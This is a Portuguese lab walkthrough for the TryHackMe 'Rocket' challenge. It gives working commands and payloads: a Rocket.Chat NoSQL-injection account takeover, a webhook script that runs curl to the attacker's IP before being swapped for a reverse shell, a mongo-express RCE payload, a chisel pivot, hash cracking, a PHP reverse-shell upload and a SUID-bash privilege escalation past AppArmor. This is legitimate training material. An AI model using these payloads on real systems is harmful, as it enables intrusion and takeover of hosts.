# Rocket - guia de resolução

Sala: [Rocket](https://tryhackme.com/room/rocket) · Tipo: Challenge · Dificuldade: Hard

A sala encadeia Rocket.Chat, mongo-express, Bolt CMS e uma configuração restritiva de AppArmor. Use a Kali local conectada à VPN do TryHackMe. Inicie a Lab Machine e substitua `<IP>` e `<KALI_IP>` pelos endereços da sua sessão. A AttackBox não é necessária.

## 1. Reconhecimento e acesso ao Rocket.Chat

```bash
nmap -Pn -sC -sV -p- <IP>
printf '%s\n' '<IP> rocket.thm chat.rocket.thm' | sudo tee -a /etc/hosts
curl -I http://rocket.thm/
curl -I http://chat.rocket.thm/
```

A página principal é Bolt CMS. O subdomínio `chat.rocket.thm` roda Rocket.Chat 3.12.1. Registre uma conta comum no chat com um e-mail seu do laboratório e identifique o e-mail do administrador pela interface e pelas mensagens. A versão é vulnerável à injeção NoSQL em `getPasswordPolicy` (CVE-2021-22911), que permite recuperar um token de redefinição por comparação cega com `$regex`. O [exploit de referência](https://github.com/CsEnox/CVE-2021-22911) implementa esse procedimento; confira as dependências e os argumentos no README antes de executá-lo:

```bash
git clone https://github.com/CsEnox/CVE-2021-22911.git
cd CVE-2021-22911
python3 -m venv .venv
. .venv/bin/activate
pip install -r requirements.txt  # se o repositório trouxer este arquivo
python3 exploit.py -u '<EMAIL_COMUM>' -a '<EMAIL_ADMIN>' -t 'http://chat.rocket.thm'
```

Se a execução chegar à tentativa de gerar um TOTP a partir de `ices.totp is undefined`, verifique se o administrador realmente usa 2FA. Quando não usa, o próprio projeto documenta o fluxo direto: solicitar redefinição do administrador, extrair `services.password.reset.token` pela consulta autenticada e alterar a senha sem gerar TOTP. Entre no painel administrativo e crie uma integração **Incoming WebHook** com script ativo. A estrutura a seguir executa uma chamada de teste quando o webhook é acionado:

```javascript
class Script {
  process_incoming_request({ request }) {
    const requireModule = console.log.constructor('return process.mainModule.require')();
    requireModule('child_process').exec('curl http://<KALI_IP>:9000/prova');
    return { content: { text: 'ok' } };
  }
}
```

Sirva um diretório na Kali (`python3 -m http.server 9000`), acione a URL da integração e confirme a requisição recebida. Troque o comando de teste por uma conexão reversa ao seu listener. O shell inicial será do usuário `rocketchat` dentro de um contêiner.

## 2. Pivot para o mongo-express e acesso ao backup

No contêiner, `env | grep -E 'MONGO|DB_'` revela o serviço `MONGO_WEB_INTERFACE` na rede interna. Faça um túnel SOCKS da Kali para o contêiner com chisel, ou outro encaminhador equivalente. Um exemplo com chisel:

```bash
# Kali: coloque o binário chisel disponível ao contêiner e inicie o servidor
chisel server --reverse --port 8000

# No shell rocketchat:
./chisel client <KALI_IP>:8000 R:1080:socks

# Kali: teste o serviço interno pelo proxy
curl --socks5-hostname 127.0.0.1:1080 -u admin:pass \
  http://172.17.0.4:8081/
```

Confirme o endereço interno na variável de ambiente da sua instância. O painel usa autenticação básica `admin:pass`. A rota `/checkValid` do mongo-express está vulnerável à CVE-2019-10758. Faça primeiro um teste inofensivo; a carga `document` abaixo executa `id` no segundo contêiner:

```bash
curl --socks5-hostname 127.0.0.1:1080 -u admin:pass \
  http://172.17.0.4:8081/checkValid \
  --data-urlencode 'document=this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id")'
```

Para obter shell, use o mesmo parâmetro com um comando que baixe e execute um payload de conexão reversa servido pela Kali. Nesse contêiner, procure `/backup/db_backup/meteor/users.bson`. Extraia o hash bcrypt do usuário `terrance` do backup (com `bsondump` ou `strings`) e recupere a senha com um dicionário:

```bash
hashcat -m 3200 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
hashcat -m 3200 --show hash.txt
```

Use a senha recuperada com o usuário `admin` no painel Bolt em `http://rocket.thm/bolt/login`.

## 3. Shell no host e flag de usuário

No Bolt, em **Configuration**, acrescente `php` a `accept_file_types` e `accept_media_types`. Em **File Management**, envie um PHP de conexão reversa configurado para `<KALI_IP>`, inicie o listener correspondente e visite `http://rocket.thm/files/<ARQUIVO>.php`. Confirme `id` e `hostname`: o usuário é `alvin` no host. Leia a primeira resposta em `/home/alvin/user.txt`.

Resposta: `THM{9f8...}`

## 4. Capacidade do Ruby, AppArmor e flag de root

Verifique as capacidades e o perfil AppArmor:

```bash
getcap -r / 2>/dev/null
cat /etc/apparmor.d/usr.bin.ruby2.5
```

O Ruby tem `cap_setuid+ep`, mas o perfil limita os executáveis permitidos. Se `Process::Sys.setuid(0)` falhar no shell reverso, adicione sua chave pública em `/home/alvin/.ssh/authorized_keys` e abra uma sessão SSH como `alvin`. O perfil permite `/bin/cp` e escrita em arquivos `/tmp/.X[0-9]*-lock`. Copie `bash` para esse padrão, marque o bit SUID e use Ruby como root para copiá-lo preservando o modo:

```bash
cp /bin/bash /tmp/.X3-lock
chmod 4755 /tmp/.X3-lock
/usr/bin/ruby2.5 -e 'Process::Sys.setuid(0); exec "/bin/cp --preserve=mode /tmp/.X3-lock /tmp/.X5-lock"'
ls -l /tmp/.X5-lock
/tmp/.X5-lock -p
id
cat /root/root.txt
```

A cópia final deve pertencer a root e manter o bit SUID. O `-p` preserva o EUID ao iniciar o bash. Remova os artefatos temporários do laboratório quando terminar.

Resposta: `THM{661...}`

## Perguntas e respostas mascaradas

| # | Pergunta | Resposta mascarada |
| --- | --- | --- |
| 1 | No answer needed | Sem resposta |
| 2 | What is contained within the user.txt file? | `THM{9f8...}` |
| 3 | What is contained within the root.txt file? | `THM{661...}` |

## Recursos

- [Exploit CVE-2021-22911](https://github.com/CsEnox/CVE-2021-22911): recuperação do token, tomada da conta de administrador e execução pela integração.
- [Exploit CVE-2019-10758](https://github.com/masahiro331/CVE-2019-10758): parâmetro `document` do mongo-express.

## Arquivos auxiliares

Nenhum arquivo auxiliar local é necessário; os recursos externos e os comandos acima cobrem as etapas.
